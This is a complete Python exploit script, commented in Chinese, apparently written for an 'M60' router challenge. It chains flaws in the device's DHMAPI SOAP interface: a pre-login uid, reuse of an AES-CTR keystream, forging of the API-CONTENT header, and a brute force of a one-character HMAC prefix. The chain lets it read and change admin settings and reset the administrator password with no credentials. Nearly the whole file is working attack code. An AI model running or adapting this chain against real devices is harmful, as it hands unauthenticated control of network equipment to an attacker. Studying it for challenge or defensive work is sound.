#!/usr/bin/env python3
"""
M60 DHMAPI unified exploit / verifier.

用途:
  1. read-admin:        无密码读取受保护的 GetAdministrationSettings。
  2. write-admin-test:  无密码修改 RemoteMgtPort 后再恢复，用于验证受保护写入。
  3. change-password:  无密码修改管理员密码，并用新密码真实登录验证。

约束:
  - 无 interactive() / pause()。
  - 所有网络请求都有 timeout。
  - 全流程有 total deadline。
  - 输出机器可读 marker，方便复现实验记录。

  # 默认只读验证，不改设备状态
python3 exploit_dhmapi_unified.py

# 无密码写入 RemoteMgtPort 后自动恢复
python3 exploit_dhmapi_unified.py --mode write-admin-test

# 无密码修改管理员密码，持久生效
python3 exploit_dhmapi_unified.py --mode change-password --password 'zxcv1234.'


默认只执行 read-admin，避免无意修改设备状态。
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import html
import re
import sys
import time
import urllib.error
import urllib.request


HEX_PREFIXES = "0123456789ABCDEF"
REQUEST_TIMEOUT = 5.0
DEFAULT_TOTAL_DEADLINE = 45.0

# SetAdministrationSettings 需要保持这些字段完整，否则可能覆盖原设置。
ADMIN_FIELDS = (
    "HTTPS",
    "RemoteMgt",
    "RemoteMgtPort",
    "RemoteMgtHTTPS",
    "InboundFilter",
    "InboundIPRange",
)

# SetDeviceSettings 改密码时需要复用当前设备字段。
DEVICE_FIELDS = ("DeviceName", "PresentationURL", "CAPTCHA")


def log(marker: str, detail: str) -> None:
    """统一结构化日志，所有关键阶段都用 marker 标记。"""
    print(f"{marker} {detail}", flush=True)


def now_ms() -> str:
    """前端使用当前毫秒时间取模 2000000000000。"""
    return str(int(time.time() * 1000) % 2_000_000_000_000)


def soap(inner: str) -> str:
    """生成 DHMAPI 使用的 SOAP envelope。"""
    return (
        '<?xml version="1.0" encoding="utf-8"?>'
        '<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
        'xmlns:xsd="http://www.w3.org/2001/XMLSchema" '
        'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
        f"<soap:Body>{inner}</soap:Body></soap:Envelope>"
    )


def xml_escape(value: str) -> str:
    """写回 XML 字段前做最小转义，避免设备名/URL 中的 XML 特殊字符破坏 body。"""
    return html.escape(html.unescape(value), quote=False)


def extract_xml_value(blob: bytes, tag: str) -> str | None:
    """简单提取单值 XML tag；目标响应结构固定，不需要完整 XML parser。"""
    pattern = rb"<" + tag.encode() + rb">([^<]*)</" + tag.encode() + rb">"
    match = re.search(pattern, blob)
    if not match:
        return None
    return match.group(1).decode("utf-8", "ignore")


def first_header(headers: dict[str, str], name: str) -> str | None:
    """urllib 返回的 header 大小写不固定，这里做大小写无关匹配。"""
    target = name.lower()
    for key, value in headers.items():
        if key.lower() == target:
            return value
    return None


def without_login_auth(action: str) -> str:
    """未登录阶段前端使用 withoutloginkey 计算 API-AUTH。"""
    ts = now_ms()
    digest = hmac.new(b"withoutloginkey", (ts + action).encode(), hashlib.sha256)
    return f"{digest.hexdigest().upper()} {ts}"


def password_auth_header(action: str, private_key: str) -> str:
    """真实登录第二阶段使用 PrivateKey 计算 API-AUTH。"""
    ts = now_ms()
    digest = hmac.new(private_key.encode(), (ts + action).encode(), hashlib.sha256)
    return f"{digest.hexdigest().upper()} {ts}"


class DHMAPIExploit:
    def __init__(self, base_url: str, request_timeout: float) -> None:
        self.base_url = base_url.rstrip("/")
        self.request_timeout = request_timeout

    def post_dhmapi(
        self,
        action: str,
        body: str,
        headers: dict[str, str],
        deadline: float,
    ) -> tuple[int, dict[str, str], bytes]:
        """发送一次有界 DHMAPI POST，请求失败但有 HTTP 响应时也返回 status/body。"""
        if time.monotonic() > deadline:
            raise TimeoutError("total deadline exceeded before request")

        request_headers = {
            "API-ACTION": action,
            "Content-Type": "text/xml; charset=UTF-8",
            "User-Agent": "Mozilla/5.0",
            "X-Requested-With": "XMLHttpRequest",
        }
        request_headers.update(headers)

        req = urllib.request.Request(
            self.base_url + "/DHMAPI/",
            data=body.encode(),
            headers=request_headers,
            method="POST",
        )
        timeout = min(self.request_timeout, max(0.5, deadline - time.monotonic()))
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                return resp.status, dict(resp.headers.items()), resp.read()
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read()

    def login_request(self, deadline: float) -> str:
        """
        漏洞链第一步:
        仅发送 Login(Action=request)，不需要密码，但服务端会返回可复用 uid。
        """
        body = soap(
            "<Login><Action>request</Action><Username>Admin</Username>"
            "<LoginPassword></LoginPassword><Captcha></Captcha></Login>"
        )
        status, _, resp = self.post_dhmapi(
            "Login",
            body,
            {
                "API-AUTH": without_login_auth("Login"),
                "API-CONTENT": "null",
                "Cookie": "uid=",
            },
            deadline,
        )
        cookie = extract_xml_value(resp, "Cookie") or ""
        challenge = extract_xml_value(resp, "Challenge") or ""
        public_key = extract_xml_value(resp, "PublicKey") or ""
        log(
            "LOGIN_REQUEST_STATUS",
            f"status={status} cookie_len={len(cookie)} challenge_len={len(challenge)} publickey_len={len(public_key)}",
        )
        if status != 200 or not cookie:
            raise RuntimeError("Login(request) did not return a usable uid cookie")
        return cookie

    def harvest_device_settings_and_keystream(
        self,
        uid: str,
        deadline: float,
    ) -> tuple[dict[str, str], bytes]:
        """
        漏洞链第二步:
        GetDeviceSettings 响应 body 可见，响应头 API-Content 是同一 session key 下的
        AES-CTR(MD5(response_body).upper() + padding)。因此可以恢复 keystream。
        """
        action = "GetDeviceSettings"
        body = soap(f"<{action}></{action}>")
        status, headers, resp = self.post_dhmapi(
            action,
            body,
            {
                "API-AUTH": without_login_auth(action),
                "API-CONTENT": "null",
                "Cookie": f"uid={uid}",
            },
            deadline,
        )
        api_content = first_header(headers, "API-Content")
        log(
            "DEVICE_SETTINGS_STATUS",
            f"status={status} body_len={len(resp)} api_content_len={len(api_content or '')}",
        )
        if status != 200 or not resp or not api_content:
            raise RuntimeError("GetDeviceSettings did not return a keystream source")

        try:
            ciphertext_hex, iv_hex = api_content.split(" ", 1)
            ciphertext = bytes.fromhex(ciphertext_hex)
            bytes.fromhex(iv_hex)
        except ValueError as exc:
            raise RuntimeError("malformed API-Content response header") from exc

        known_plain = hashlib.md5(resp).hexdigest().upper().encode() + (bytes([16]) * 16)
        if len(ciphertext) < len(known_plain):
            raise RuntimeError("API-Content ciphertext shorter than expected MD5+PKCS7 plaintext")

        keystream = bytes(c ^ p for c, p in zip(ciphertext[: len(known_plain)], known_plain))
        settings = {field: extract_xml_value(resp, field) or "" for field in DEVICE_FIELDS}
        settings["CAPTCHA"] = (settings.get("CAPTCHA") or "false").lower()
        log(
            "KEYSTREAM_STATUS",
            f"cipher_len={len(ciphertext)} known_plain_len={len(known_plain)} iv={iv_hex}",
        )
        log("DEVICE_FIELDS_STATUS", compact(settings, DEVICE_FIELDS))
        return settings, keystream + b" " + iv_hex.encode()

    def forge_api_content(self, body: str, keystream_blob: bytes) -> str:
        """
        漏洞链第三步:
        用响应侧恢复的 keystream 伪造请求侧 API-CONTENT。
        rsplit 是必须的，因为 keystream 本身可能包含空格字节 0x20。
        """
        keystream, iv = keystream_blob.rsplit(b" ", 1)
        plaintext = hashlib.md5(body.encode()).hexdigest().upper().encode() + (bytes([16]) * 16)
        if len(keystream) < len(plaintext):
            raise RuntimeError("stored keystream too short for forged API-CONTENT")
        ciphertext = bytes(p ^ k for p, k in zip(plaintext, keystream))
        return f"{ciphertext.hex().upper()} {iv.decode()}"

    def brute_hmac_prefix(
        self,
        uid: str,
        action: str,
        body: str,
        api_content: str,
        deadline: float,
    ) -> tuple[str, int, dict[str, str], bytes]:
        """
        漏洞链第四步:
        服务端 API-AUTH 比较只比较 strlen(supplied_hmac)，所以固定 timestamp 后
        枚举 16 个一字符十六进制前缀即可命中。
        """
        timestamp = now_ms()
        last_status = None
        last_len = 0
        for prefix in HEX_PREFIXES:
            if time.monotonic() > deadline:
                raise TimeoutError(f"deadline exceeded while brute forcing {action}")
            status, headers, resp = self.post_dhmapi(
                action,
                body,
                {
                    "API-AUTH": f"{prefix} {timestamp}",
                    "API-CONTENT": api_content,
                    "Cookie": f"uid={uid}",
                },
                deadline,
            )
            log("PREFIX_TRY", f"action={action} prefix={prefix} status={status} body_len={len(resp)}")
            last_status, last_len = status, len(resp)
            if status != 401 and not (status == 400 and not resp):
                log("PREFIX_HIT", f"action={action} prefix={prefix} status={status} body_len={len(resp)}")
                return prefix, status, headers, resp
        raise RuntimeError(f"no one-nibble prefix accepted for {action}; last_status={last_status} last_len={last_len}")

    def call_protected(
        self,
        uid: str,
        keystream_blob: bytes,
        action: str,
        body: str,
        deadline: float,
    ) -> tuple[str, int, dict[str, str], bytes]:
        """伪造 API-CONTENT + 枚举 API-AUTH 前缀后调用受保护动作。"""
        forged_content = self.forge_api_content(body, keystream_blob)
        log("FORGED_CONTENT_STATUS", f"action={action} len={len(forged_content)} body_len={len(body)}")
        return self.brute_hmac_prefix(uid, action, body, forged_content, deadline)

    def get_admin(self, uid: str, keystream_blob: bytes, deadline: float) -> dict[str, str]:
        """无密码读取 GetAdministrationSettings。"""
        action = "GetAdministrationSettings"
        body = soap("<GetAdministrationSettings></GetAdministrationSettings>")
        _, status, _, resp = self.call_protected(uid, keystream_blob, action, body, deadline)
        result = extract_xml_value(resp, "GetAdministrationSettingsResult") or ""
        log("GET_ADMIN_STATUS", f"status={status} result={result!r} body_len={len(resp)}")
        if status != 200 or result != "OK":
            raise RuntimeError("GetAdministrationSettings bypass did not return OK")
        settings = parse_fields(resp, ADMIN_FIELDS)
        log("ADMIN_SETTINGS", compact(settings, ADMIN_FIELDS))
        return settings

    def set_admin(self, uid: str, keystream_blob: bytes, settings: dict[str, str], deadline: float) -> str:
        """无密码写入 SetAdministrationSettings。"""
        inner = "<SetAdministrationSettings>"
        for field in ADMIN_FIELDS:
            inner += f"<{field}>{xml_escape(settings.get(field, ''))}</{field}>"
        inner += "</SetAdministrationSettings>"
        body = soap(inner)

        _, status, _, resp = self.call_protected(uid, keystream_blob, "SetAdministrationSettings", body, deadline)
        result = extract_xml_value(resp, "SetAdministrationSettingsResult") or ""
        log(
            "SET_ADMIN_STATUS",
            f"status={status} result={result!r} port={settings.get('RemoteMgtPort')!r} body_len={len(resp)}",
        )
        if status != 200 or result not in {"OK", "RESTART", "REBOOT"}:
            raise RuntimeError("SetAdministrationSettings bypass did not return a success result")
        return result

    def forge_ctr_field(self, plaintext: str, keystream_blob: bytes) -> str:
        """
        伪造 AdminPassword 字段密文。
        该字段和 API-CONTENT 使用相同 AES-256-CTR + PKCS#7 + `cipherhex IVhex` 格式。
        """
        keystream, iv = keystream_blob.rsplit(b" ", 1)
        raw = plaintext.encode()
        pad_len = 16 - (len(raw) % 16)
        if pad_len == 0:
            pad_len = 16
        padded = raw + bytes([pad_len]) * pad_len
        if len(keystream) < len(padded):
            raise RuntimeError("stored keystream too short for encrypted field forgery")
        ciphertext = bytes(p ^ k for p, k in zip(padded, keystream))
        log(
            "ENCRYPTED_PASSWORD_STATUS",
            f"plain_len={len(raw)} padded_len={len(padded)} cipher_len={len(ciphertext)} iv={iv.decode()}",
        )
        return f"{ciphertext.hex().upper()} {iv.decode()}"

    def set_device_password(
        self,
        uid: str,
        keystream_blob: bytes,
        device_settings: dict[str, str],
        password: str,
        deadline: float,
    ) -> str:
        """无密码调用 SetDeviceSettings 修改管理员密码。"""
        encrypted_password = self.forge_ctr_field(password, keystream_blob)
        inner = (
            "<SetDeviceSettings>"
            f"<DeviceName>{xml_escape(device_settings.get('DeviceName', ''))}</DeviceName>"
            f"<AdminPassword>{encrypted_password}</AdminPassword>"
            f"<PresentationURL>{xml_escape(device_settings.get('PresentationURL', ''))}</PresentationURL>"
            f"<CAPTCHA>{xml_escape(device_settings.get('CAPTCHA', 'false') or 'false')}</CAPTCHA>"
            "<ChangePassword>true</ChangePassword>"
            "</SetDeviceSettings>"
        )
        body = soap(inner)

        _, status, _, resp = self.call_protected(uid, keystream_blob, "SetDeviceSettings", body, deadline)
        result = extract_xml_value(resp, "SetDeviceSettingsResult") or ""
        log("SET_DEVICE_STATUS", f"status={status} result={result!r} body_len={len(resp)}")
        if status != 200 or result.upper() not in {"OK", "RESTART", "REBOOT"}:
            raise RuntimeError("SetDeviceSettings did not return a success result")
        return result

    def password_login_challenge(self, deadline: float) -> tuple[str, str, str, str]:
        """正常登录第一阶段，用于最终验证新密码确实可登录。"""
        body = soap(
            "<Login><Action>request</Action><Username>Admin</Username>"
            "<LoginPassword></LoginPassword><Captcha></Captcha></Login>"
        )
        status, _, resp = self.post_dhmapi(
            "Login",
            body,
            {
                "API-AUTH": without_login_auth("Login"),
                "API-CONTENT": "null",
                "Cookie": "uid=",
            },
            deadline,
        )
        cookie = extract_xml_value(resp, "Cookie") or ""
        challenge = extract_xml_value(resp, "Challenge") or ""
        public_key = extract_xml_value(resp, "PublicKey") or ""
        salt_hash = extract_xml_value(resp, "SaltHash") or ""
        log(
            "PASSWORD_LOGIN_REQUEST_STATUS",
            (
                f"status={status} cookie_len={len(cookie)} challenge_len={len(challenge)} "
                f"publickey_len={len(public_key)} salthash_len={len(salt_hash)}"
            ),
        )
        if status != 200 or not cookie or not challenge or not public_key:
            raise RuntimeError("Login(request) for password verification did not return required fields")
        return cookie, challenge, public_key, salt_hash

    def verify_password_login(self, password: str, deadline: float) -> bool:
        """使用目标密码走完整 Login(request) -> Login(login)，证明密码修改已生效。"""
        cookie, challenge, public_key, salt_hash = self.password_login_challenge(deadline)
        login_secret = derive_login_secret(password, salt_hash)
        private_key = hmac.new(
            (public_key + login_secret).encode(),
            challenge.encode(),
            hashlib.sha256,
        ).hexdigest().upper()
        login_password = hmac.new(
            private_key.encode(),
            challenge.encode(),
            hashlib.sha256,
        ).hexdigest().upper()

        body = soap(
            "<Login><Action>login</Action><Username>Admin</Username>"
            f"<LoginPassword>{login_password}</LoginPassword><Captcha></Captcha></Login>"
        )
        status, _, resp = self.post_dhmapi(
            "Login",
            body,
            {
                "API-AUTH": password_auth_header("Login", private_key),
                "API-CONTENT": "null",
                "Cookie": f"uid={cookie}",
            },
            deadline,
        )
        result = extract_xml_value(resp, "LoginResult") or ""
        log("PASSWORD_LOGIN_STATUS", f"status={status} result={result!r} body_len={len(resp)}")
        return status == 200 and result.lower() != "failed" and result != ""

    def verify_password_with_retries(self, password: str, deadline: float) -> bool:
        """密码写入后可能有短暂应用延迟，最多做 3 次有界验证。"""
        for attempt in range(1, 4):
            if time.monotonic() > deadline:
                raise TimeoutError("deadline exceeded before password verification")
            try:
                if self.verify_password_login(password, deadline):
                    log("PASSWORD_VERIFY_STATUS", f"attempt={attempt} success=true")
                    return True
                log("PASSWORD_VERIFY_STATUS", f"attempt={attempt} success=false")
            except Exception as exc:
                log("PASSWORD_VERIFY_STATUS", f"attempt={attempt} error={type(exc).__name__}: {exc}")
            time.sleep(0.75)
        return False


def parse_fields(resp: bytes, fields: tuple[str, ...]) -> dict[str, str]:
    return {field: extract_xml_value(resp, field) or "" for field in fields}


def compact(settings: dict[str, str], fields: tuple[str, ...]) -> str:
    return " ".join(f"{field}={settings.get(field, '')!r}" for field in fields)


def derive_login_secret(password: str, salt_hash: str) -> str:
    """前端 SaltHash 分支使用 CryptoJS PBKDF2，默认 SHA1，32 字节后 Base64。"""
    if not salt_hash:
        return password
    derived = hashlib.pbkdf2_hmac("sha1", password.encode(), salt_hash.encode(), 5000, 32)
    return base64.b64encode(derived).decode()


def choose_target_port(current: str, preferred: str | None) -> str:
    """write-admin-test 模式使用的临时端口。"""
    if preferred and preferred != current:
        return preferred
    if current != "8082":
        return "8082"
    return "8083"


def run_read_admin(client: DHMAPIExploit, deadline: float) -> int:
    log(
        "HYPOTHESIS",
        "pre-login uid plus one-nibble API-AUTH prefix and AES-CTR keystream reuse allows protected admin read",
    )
    uid = client.login_request(deadline)
    _, keystream_blob = client.harvest_device_settings_and_keystream(uid, deadline)
    client.get_admin(uid, keystream_blob, deadline)
    log("VERIFY_STAGE_OK", "auth_bypass_confirmed")
    return 0


def run_write_admin_test(client: DHMAPIExploit, deadline: float, preferred_port: str | None) -> int:
    log(
        "HYPOTHESIS",
        "the protected SetAdministrationSettings write path is reachable without knowing the admin password",
    )
    original = None
    changed = False
    try:
        uid = client.login_request(deadline)
        _, keystream_blob = client.harvest_device_settings_and_keystream(uid, deadline)

        original = client.get_admin(uid, keystream_blob, deadline)
        log("ORIGINAL_ADMIN", compact(original, ADMIN_FIELDS))

        target = dict(original)
        target["RemoteMgt"] = original.get("RemoteMgt", "false") or "false"
        target["RemoteMgtHTTPS"] = original.get("RemoteMgtHTTPS", "false") or "false"
        target["RemoteMgtPort"] = choose_target_port(original.get("RemoteMgtPort", "8081"), preferred_port)
        log("TARGET_ADMIN", compact(target, ADMIN_FIELDS))

        client.set_admin(uid, keystream_blob, target, deadline)
        changed = True
        time.sleep(0.5)

        readback = client.get_admin(uid, keystream_blob, deadline)
        log("READBACK_ADMIN", compact(readback, ADMIN_FIELDS))
        if readback.get("RemoteMgtPort") != target["RemoteMgtPort"]:
            raise RuntimeError("RemoteMgtPort did not change after SetAdministrationSettings")

        client.set_admin(uid, keystream_blob, original, deadline)
        changed = False
        time.sleep(0.5)

        restored = client.get_admin(uid, keystream_blob, deadline)
        log("RESTORE_ADMIN", compact(restored, ADMIN_FIELDS))
        if restored.get("RemoteMgtPort") != original.get("RemoteMgtPort"):
            raise RuntimeError("RemoteMgtPort did not restore to original value")

        log("VERIFY_STAGE_OK", "admin_write_bypass_confirmed_and_restored")
        return 0
    except Exception:
        if changed and original is not None:
            log("RECOVERY_ACTION", "attempt_restore_original_admin_settings")
            try:
                recovery_deadline = time.monotonic() + 10.0
                uid = client.login_request(recovery_deadline)
                _, keystream_blob = client.harvest_device_settings_and_keystream(uid, recovery_deadline)
                client.set_admin(uid, keystream_blob, original, recovery_deadline)
                log("RECOVERY_STATUS", "restore_attempted")
            except Exception as recovery_exc:
                log("RECOVERY_STATUS", f"restore_failed {type(recovery_exc).__name__}: {recovery_exc}")
        raise


def run_change_password(client: DHMAPIExploit, deadline: float, password: str) -> int:
    log(
        "HYPOTHESIS",
        "the unauthenticated admin-write primitive can forge AES-CTR AdminPassword and change the admin password",
    )
    log("TARGET_PASSWORD", f"value={password!r}")

    uid = client.login_request(deadline)
    device_settings, keystream_blob = client.harvest_device_settings_and_keystream(uid, deadline)
    result = client.set_device_password(uid, keystream_blob, device_settings, password, deadline)
    log("SET_RESULT_STATUS", f"result={result!r} password_left_as_target=true")

    time.sleep(1.0)
    if not client.verify_password_with_retries(password, deadline):
        log("VERIFY_STAGE_FAIL", "new_password_login_failed")
        return 1

    log("VERIFY_STAGE_OK", "password_change_bypass_confirmed")
    return 0


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Unified DHMAPI auth bypass exploit/verifier for the M60 challenge.",
    )
    parser.add_argument("--base-url", default="http://127.0.0.1:80", help="Target base URL, default: %(default)s")
    parser.add_argument(
        "--mode",
        choices=("read-admin", "write-admin-test", "change-password"),
        default="read-admin",
        help="Operation mode. Default is safe read-only verification.",
    )
    parser.add_argument(
        "--password",
        default="zxcv1234.",
        help="Password used by --mode change-password. This action is persistent.",
    )
    parser.add_argument(
        "--test-port",
        default=None,
        help="Temporary RemoteMgtPort used by --mode write-admin-test. Restored after verification.",
    )
    parser.add_argument("--timeout", type=float, default=REQUEST_TIMEOUT, help="Per-request timeout in seconds.")
    parser.add_argument(
        "--deadline",
        type=float,
        default=DEFAULT_TOTAL_DEADLINE,
        help="Total deadline for one run in seconds.",
    )
    return parser.parse_args()


def main() -> int:
    args = parse_args()
    deadline = time.monotonic() + args.deadline
    client = DHMAPIExploit(args.base_url, args.timeout)
    log("TARGET", f"base_url={args.base_url!r} mode={args.mode!r} deadline={args.deadline}")

    try:
        if args.mode == "read-admin":
            return run_read_admin(client, deadline)
        if args.mode == "write-admin-test":
            return run_write_admin_test(client, deadline, args.test_port)
        if args.mode == "change-password":
            return run_change_password(client, deadline, args.password)
        raise RuntimeError(f"unsupported mode: {args.mode}")
    except TimeoutError as exc:
        log("VERIFY_STAGE_FAIL", f"timeout {exc}")
        return 2
    except Exception as exc:
        log("VERIFY_STAGE_FAIL", f"{type(exc).__name__}: {exc}")
        return 1


if __name__ == "__main__":
    sys.exit(main())
